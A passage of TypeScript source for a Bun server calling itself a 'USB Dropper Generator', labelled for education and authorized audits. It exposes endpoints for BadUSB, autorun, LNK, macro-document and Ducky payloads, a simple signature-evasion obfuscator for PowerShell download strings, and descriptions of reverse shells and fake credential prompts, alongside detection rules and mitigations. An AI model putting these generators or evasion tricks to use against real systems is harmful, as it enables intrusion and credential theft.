        { phase: 'Objective', time: 'T+10s+', action: 'Attack objective achieved', detectionChance: (baseDetection + 10) + '%' }
      );
  }

  // Calculate adjusted probability
  const adjustedDetection = Math.min(95, Math.max(5, baseDetection + envMod.detectionBonus + privMod.detectionBonus + epImpact));
  const successProbability = Math.max(5, 100 - adjustedDetection - envMod.successPenalty - privMod.successPenalty);

  // Generate recommendations
  const recommendations: string[] = [];
  
  if (!req.environmentFactors?.usbPortRestrictions) {
    recommendations.push('Implement USB port restrictions or disable unused ports');
  }
  if (!req.endpointProtection.includes('EDR')) {
    recommendations.push('Deploy Endpoint Detection and Response (EDR) solution');
  }
  if (!req.endpointProtection.includes('ApplicationWhitelisting')) {
    recommendations.push('Implement application whitelisting (AppLocker/WDAC)');
  }
  if (req.userPrivileges !== 'admin') {
    recommendations.push('Enforce least privilege - users should not have local admin rights');
  }
  recommendations.push('Conduct regular security awareness training on USB risks');
  recommendations.push('Enable comprehensive audit logging for USB device connections');

  return {
    timeline,
    successProbability,
    riskScore: calculateRiskScore(successProbability, vector.difficulty),
    recommendations
  };
}

function calculateRiskScore(successProb: number, difficulty: string): number {
  const difficultyMultiplier: Record<string, number> = {
    'Low': 1.2,
    'Medium': 1.0,
    'High': 0.85,
    'Very High': 0.7
  };
  
  return Math.round(successProb * (difficultyMultiplier[difficulty] || 1));
}

// ============================================================================
// RISK ASSESSMENT
// ============================================================================

function assessRisk(req: RiskAssessmentRequest): {
  overallRisk: 'Critical' | 'High' | 'Medium' | 'Low';
  riskScore: number;
  factors: Array<{ factor: string; status: boolean; impact: string; recommendation: string }>;
  mitigations: string[];
} {
  const factors: Array<{ factor: string; status: boolean; impact: string; recommendation: string }> = [];
  let score = 50; // Base risk score

  // Evaluate each environmental factor
  const checks = [
    {
      factor: 'USB Port Restrictions',
      status: req.environmentFactors.usbPortRestrictions,
      positiveImpact: '-20 points (significant reduction)',
      negativeImpact: '+25 points (major vulnerability)',
      recommendation: 'Implement Group Policy to restrict USB storage devices'
    },
    {
      factor: 'Endpoint Protection',
      status: req.environmentFactors.endpointProtection,
      positiveImpact: '-15 points (good coverage)',
      negativeImpact: '+30 points (no visibility)',
      recommendation: 'Deploy EDR with USB device monitoring capabilities'
    },
    {
      factor: 'Security Awareness Training',
      status: req.environmentFactors.userAwarenessTraining,
      positiveImpact: '-10 points (human firewall)',
      negativeImpact: '+15 points (users are targets)',
      recommendation: 'Mandatory annual security training including USB threat module'
    },
    {
      factor: 'Network Segmentation',
      status: req.environmentFactors.networkSegmentation,
      positiveImpact: '-10 points (limits lateral movement)',
      negativeImpact: '+15 points (flat network)',
      recommendation: 'Segment networks to limit USB-originated breach blast radius'
    },
    {
      factor: 'Device Encryption',
      status: req.environmentFactors.deviceEncryption,
      positiveImpact: '-5 points (protects data at rest)',
      negativeImpact: '+10 points (data easily accessible)',
      recommendation: 'Enforce BitLocker/FileVault on all endpoints'
    }
  ];

  for (const check of checks) {
    factors.push({
      factor: check.factor,
      status: check.status,
      impact: check.status ? check.positiveImpact : check.negativeImpact,
      recommendation: check.recommendation
    });

    if (check.status) {
      score -= parseInt(check.positiveImpact);
    } else {
      score += parseInt(check.negativeImpact);
    }
  }

  // Attacker skill modifier
  const skillModifier: Record<string, number> = {
    'novice': -15,
    'intermediate': 0,
    'advanced': 15,
    'expert': 25
  };
  score += skillModifier[req.attackerSkillLevel] || 0;

  // Vector-specific adjustments
  const vectorRisk: Record<string, number> = {
    'badusb': 10,
    'autorun': 5,
    'uac_bypass': 15,
    'firmware_reprogramming': 20,
    'charging_station': 10,
    'copy_paste_leakage': 5,
    'lnk_attack': 8,
    'scf_attack': 12
  };
  score += vectorRisk[req.vectorType] || 0;

  // Clamp score
  score = Math.max(0, Math.min(100, score));

  // Determine risk level
  let overallRisk: 'Critical' | 'High' | 'Medium' | 'Low';
  if (score >= 75) overallRisk = 'Critical';
  else if (score >= 55) overallRisk = 'High';
  else if (score >= 35) overallRisk = 'Medium';
  else overallRisk = 'Low';

  // Generate mitigations
  const mitigations = factors
    .filter(f => !f.status)
    .map(f => f.recommendation);
  
  mitigations.push(
    'Implement USB device allowlisting with approved device database',
    'Deploy Data Loss Prevention (DLP) for removable media',
    'Consider hardware-based USB port locks for high-security areas',
    'Establish incident response procedures for USB-related security events'
  );

  return {
    overallRisk,
    riskScore: score,
    factors,
    mitigations: [...new Set(mitigations)]
  };
}

// ============================================================================
// UTILITY FUNCTIONS
// ============================================================================

function obfuscatePayload(payload: string): string {
  // Simple obfuscation for educational purposes
  // Real attackers use more sophisticated methods
  
  // Method 1: Variable substitution
  let obfuscated = payload
    .replace(/powershell/gi, 'pOwErShElL')
    .replace(/New-Object/gi, 'NeW-oBjEcT')
    .replace(/Net.WebClient/gi, 'NeT.WeBlIeNt');
  
  // Method 2: Add junk whitespace (simulated)
  // In reality, this would be done differently
  
  return obfuscated;
}

function generateExplanation(vectorType: string, subType: string): string {
  const explanations: Record<string, Record<string, string>> = {
    badusb: {
      powershell: 'This payload opens Run dialog (Win+R), types a PowerShell command, and presses Enter. The command can download additional payloads, establish reverse shells, or execute arbitrary code.',
      cmd: 'Opens Command Prompt and executes the specified command. Useful for simple tasks or as a first-stage payload.',
      download_execute: 'Downloads and executes a PowerShell script from a remote URL. Commonly used to fetch stage 2 payloads.',
      reverse_shell: 'Establishes an outbound connection to attacker-controlled listener, providing interactive shell access.',
      credential_harvest: 'Displays a fake Windows credential dialog, capturing entered username/password.'
    },
    autorun: {
      inf: 'Traditional autorun.inf file. Modern Windows systems ignore these by default, but legacy/embedded systems may still process them.',
      scf: 'Windows Shortcut file that triggers NTLM authentication to attacker-controlled server when Explorer renders the icon.',
      lnk: 'Creates a malicious shortcut file. When double-clicked, executes hidden command instead of appearing target.',
      hta: 'HTML Application file that executes VBScript/JavaScript with local system privileges.',
      js: 'JavaScript file executed by WScript engine, commonly used for initial access.'
    },
    document: {
      word_macro: 'VBA macro embedded in Word document. Triggers on document open event.',
      excel_macro: 'VBA macro in Excel workbook. Executes on workbook open.',
      ppt_macro: 'PowerPoint macro triggering on slideshow start.',
      rtf_exploit: 'Rich Text Format exploiting Equation Editor or similar vulnerabilities.',
      pdf_js: 'PDF with embedded JavaScript. Most readers disable JS by default now.'
    }
  };

  return explanations[vectorType]?.[subType] || 'Educational payload for security awareness training.';
}

// ============================================================================
// HTTP SERVER
// ============================================================================

const server = Bun.serve({
  port: PORT,
  async fetch(request: Request): Promise<Response> {
    const url = new URL(request.url);
    const path = url.pathname;
    const method = request.method;

    // CORS headers
    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type, Authorization',
      'Content-Type': 'application/json'
    };

    // Handle preflight
    if (method === 'OPTIONS') {
      return new Response(null, { headers: corsHeaders });
    }

    try {
      // ====================================================================
      // HEALTH CHECK
      // ====================================================================
      if (path === '/api/health' && method === 'GET') {
        return Response.json({
          status: 'healthy',
          service: 'USB Dropper Generator',
          version: '1.0.0',
          timestamp: new Date().toISOString(),
          uptime: process.uptime(),
          port: PORT,
          endpoints: [
            'POST /api/generate/badusb',
            'POST /api/generate/autorun',
            'POST /api/generate/lnk',
            'POST /api/generate/document',
            'POST /api/generate/ducky',
            'POST /api/simulate/attack',
            'POST /api/detect/rules',
            'GET /api/vectors/list',
            'GET /api/templates/library',
            'POST /api/assess/risk',
            'GET /api/reports/summary'
          ]
        }, { headers: corsHeaders });
      }

      // ====================================================================
      // BADUSB PAYLOAD GENERATION
      // ====================================================================
      if (path === '/api/generate/badusb' && method === 'POST') {
        const body = await request.json() as BadUSBRequest;
        const result = generateBadUSBPayload(body);
        
        return Response.json({
          success: true,
          vector: 'BadUSB',
          ...result,
          warnings: [
            'For educational/security audit purposes only',
            'BadUSB requires specialized hardware (Teensy, Rubber Ducky)',
            'Modern systems may have partial mitigations'
          ]
        }, { headers: corsHeaders });
      }

      // ====================================================================
      // AUTORUN PAYLOAD GENERATION
      // ====================================================================
      if (path === '/api/generate/autorun' && method === 'POST') {
        const body = await request.json() as AutorunRequest;
        const result = generateAutorunPayload(body);
        
        return Response.json({
          success: true,
          vector: 'Autorun/Autoplay',
          ...result,
          warnings: [
            'Autorun disabled by default in modern Windows',
            'May still work on embedded/legacy systems',
            'Often combined with social engineering'
          ]
        }, { headers: corsHeaders });
      }

      // ====================================================================
      // LNK FILE GENERATION
      // ====================================================================
      if (path === '/api/generate/lnk' && method === 'POST') {
        const body = await request.json() as LNKRequest;
        const result = {
          content: generateLNKContent(body),
          filename: 'malicious.lnk',
          explanation: generateExplanation('lnk_attack', 'lnk'),
          binaryStructure: {
            headerSize: 76,
            linkFlags: ['HasLinkTargetIDList', 'HasLinkInfo', 'IsUnicode'],
            target: body.targetPath,
            arguments: body.arguments || '',
            showCmd: body.showCmd === 'hidden' ? 0 : 1
          }
        };
        
        return Response.json({
          success: true,
          vector: 'Malicious LNK',
          ...result,
          warnings: [
            'LNK files execute commands when double-clicked',
            'Can be disguised with custom icons',
            'Common phishing vector via email attachments'
          ]
        }, { headers: corsHeaders });
      }

      // ====================================================================
      // DOCUMENT PAYLOAD GENERATION
      // ====================================================================
      if (path === '/api/generate/document' && method === 'POST') {
        const body = await request.json() as DocumentRequest;
        const result = generateDocumentPayload(body);
        
        return Response.json({
          success: true,
          vector: 'Malicious Document',
          ...result,
          warnings: [
            'Macros must be enabled by victim',
            'Default Office settings block unsigned macros',
            'Requires social engineering to enable content'
          ]
        }, { headers: corsHeaders });
      }

      // ====================================================================
      // DUCKY SCRIPT CONVERTER
      // ====================================================================
      if (path === '/api/generate/ducky' && method === 'POST') {
        const body = await request.json() as DuckyScriptRequest;
        const result = convertToDuckyScript(body);
        
        return Response.json({
          success: true,
          vector: 'Ducky Script (BadUSB)',
          ...result,
          compatibleDevices: [
            'USB Rubber Ducky',
            'Teensy',
            'Digispark',
            'Bash Bunny',
            'KeyGrabber',
            'Custom Arduino/HID devices'
          ],
          usageNotes: [
            'Flash script to device using appropriate tool',
            'Test in isolated VM environment first',
            'DEFAULT_DELAY may need adjustment for target OS speed'
          ]
        }, { headers: corsHeaders });
      }

      // ====================================================================
      // ATTACK SIMULATION
      // ====================================================================
      if (path === '/api/simulate/attack' && method === 'POST') {
        const body = await request.json() as SimulationRequest;
        
        // Add missing field for compatibility
        (body as any).environmentFactors = (body as any).environmentFactors || {};
        
        const result = simulateAttack(body);
        
        return Response.json({
          success: true,
          simulation: {
            requestedVector: body.attackVector,
            targetEnvironment: body.targetEnvironment,
            userPrivileges: body.userPrivileges,
            endpointProtection: body.endpointProtection,
            ...result
          },
          timestamp: new Date().toISOString()
        }, { headers: corsHeaders });
      }

      // ====================================================================
      // DETECTION RULES
      // ====================================================================
      if (path === '/api/detect/rules' && method === 'POST') {
        const body = await request.json().catch(() => ({}));
        const filterVector = body?.vectorType;
        const filterSeverity = body?.severity;
        
        let rules = [...detectionRules];
        
        if (filterVector) {
          // Filter by relevance to vector type
          const vectorMap: Record<string, string[]> = {
            badusb: ['USB001', 'USB002', 'USB007'],
            autorun: ['USB003', 'USB002'],
            lnk_attack: ['USB004'],
            document: ['USB010'],
            scf_attack: ['USB006'],
            copy_paste_leakage: ['USB005'],
            uac_bypass: ['USB009'],
            charging_station: ['USB008']
          };
          rules = rules.filter(r => (vectorMap[filterVector] || []).includes(r.ruleId));
        }
        
        if (filterSeverity) {
          rules = rules.filter(r => r.severity === filterSeverity);
        }
        
        return Response.json({
          success: true,
          totalRules: rules.length,
          rules,
          implementationNotes: [
            'Rules should be implemented in SIEM/SOAR solutions',
            'Tune thresholds to reduce false positives in your environment',
            'Combine multiple rules for higher confidence detection',
            'Regular review recommended as threats evolve'
          ]
        }, { headers: corsHeaders });
      }

      // ====================================================================
      // LIST ATTACK VECTORS
      // ====================================================================
      if (path === '/api/vectors/list' && method === 'GET') {
        return Response.json({
          success: true,
          totalVectors: attackVectors.length,
          vectors: attackVectors,
          categories: [...new Set(attackVectors.map(v => v.category))]
        }, { headers: corsHeaders });
      }

      // ====================================================================
      // TEMPLATE LIBRARY
      // ====================================================================
      if (path === '/api/templates/library' && method === 'GET') {
        const params = url.searchParams;
        const category = params.get('category');
        const platform = params.get('platform');
        
        let templates = [...payloadTemplates];
        
        if (category) {
          templates = templates.filter(t => t.category.toLowerCase() === category.toLowerCase());
        }
        
        if (platform) {
          templates = templates.filter(t => t.platform.toLowerCase() === platform.toLowerCase());
        }
        
        return Response.json({
          success: true,
          totalTemplates: templates.length,
          templates,
          categories: [...new Set(payloadTemplates.map(t => t.category))],
          platforms: [...new Set(payloadTemplates.map(t => t.platform))],
          languages: [...new Set(payloadTemplates.map(t => t.language))]
        }, { headers: corsHeaders });
      }

      // ====================================================================
      // RISK ASSESSMENT
      // ====================================================================
      if (path === '/api/assess/risk' && method === 'POST') {
        const body = await request.json() as RiskAssessmentRequest;
        const result = assessRisk(body);
        
        return Response.json({
          success: true,
          assessment: {
            requestedAt: new Date().toISOString(),
            ...result
          },
          disclaimers: [
            'Risk scores are estimates for educational purposes',
            'Actual risk varies based on specific environment configuration',
            'Regular assessments recommended'
          ]
        }, { headers: corsHeaders });
      }

      // ====================================================================
      // SUMMARY REPORT
      // ====================================================================
      if (path === '/api/reports/summary' && method === 'GET') {
        return Response.json({
          success: true,
          report: {
            title: 'USB Attack Vector Assessment Summary',
            generatedAt: new Date().toISOString(),
            serviceVersion: '1.0.0',
            
            overview: {
              totalAttackVectors: attackVectors.length,
              totalDetectionRules: detectionRules.length,
              totalPayloadTemplates: payloadTemplates.length,
              supportedPlatforms: ['Windows', 'macOS', 'Linux', 'Mobile']
            },
            
            vectorsByDifficulty: {
              Low: attackVectors.filter(v => v.difficulty === 'Low').length,
              Medium: attackVectors.filter(v => v.difficulty === 'Medium').length,
              High: attackVectors.filter(v => v.difficulty === 'High').length,
              'Very High': attackVectors.filter(v => v.difficulty === 'Very High').length
            },
            
            rulesBySeverity: {
              Critical: detectionRules.filter(r => r.severity === 'critical').length,
              High: detectionRules.filter(r => r.severity === 'high').length,
              Medium: detectionRules.filter(r => r.severity === 'medium').length
            },
            
            topThreats: attackVectors
              .sort((a, b) => {
                const aDet = parseInt(a.detectionRate.split('-')[0]);
                const bDet = parseInt(b.detectionRate.split('-')[0]);
                return aDet - bDet;
              })
              .slice(0, 5)
              .map(v => ({ id: v.id, name: v.name, detectionRate: v.detectionRate })),
            
            keyRecommendations: [
              'Implement USB device control policies',
              'Deploy endpoint protection with USB monitoring',
              'Conduct regular security awareness training',
              'Enable comprehensive audit logging',
              'Develop incident response procedures for USB threats'
            ]
          }
        }, { headers: corsHeaders });
      }

      // ====================================================================
      // 404 - NOT FOUND
      // ====================================================================
      return Response.json({
        success: false,
        error: 'Endpoint not found',
        availableEndpoints: [
          'GET /api/health',
          'POST /api/generate/badusb',
          'POST /api/generate/autorun',
          'POST /api/generate/lnk',
          'POST /api/generate/document',
          'POST /api/generate/ducky',
          'POST /api/simulate/attack',
          'POST /api/detect/rules',
          'GET /api/vectors/list',
          'GET /api/templates/library',
          'POST /api/assess/risk',
          'GET /api/reports/summary'
        ]
      }, { status: 404, headers: corsHeaders });

    } catch (error) {
      console.error('Error processing request:', error);
      return Response.json({
        success: false,
        error: 'Internal server error',
        message: error instanceof Error ? error.message : 'Unknown error'
      }, { status: 500, headers: corsHeaders });
    }
  }
});

console.log(`
╔══════════════════════════════════════════════════════════════╗
║         USB DROPPER GENERATOR - Attack Vector Simulator     ║
║           SECURITI Enterprise Security Platform             ║
╠══════════════════════════════════════════════════════════════╣
║  Service running on: http://localhost:${PORT}                    ║
║  Health Check: GET /api/health                              ║
║                                                              ║
║  ⚠️  EDUCATIONAL USE ONLY - Security Audit Tool             ║
║  For authorized security testing and awareness training     ║
╚══════════════════════════════════════════════════════════════╝
`);

console.log('Available API Endpoints:');
console.log('  POST /api/generate/badusb   - Generate BadUSB payload');
console.log('  POST /api/generate/autorun  - Create autorun payload');
console.log('  POST /api/generate/lnk     - Generate malicious LNK');
console.log('  POST /api/generate/document - Create malicious document');
console.log('  POST /api/generate/ducky   - Convert to Ducky script');
console.log('  POST /api/simulate/attack  - Simulate USB attack flow');
console.log('  POST /api/detect/rules     - Get detection rules');
console.log('  GET  /api/vectors/list     - List attack vectors');
console.log('  GET  /api/templates/library - Payload template library');
console.log('  POST /api/assess/risk      - Risk assessment calculator');
console.log('  GET  /api/reports/summary  - Generate summary report');
console.log('');

export { server };
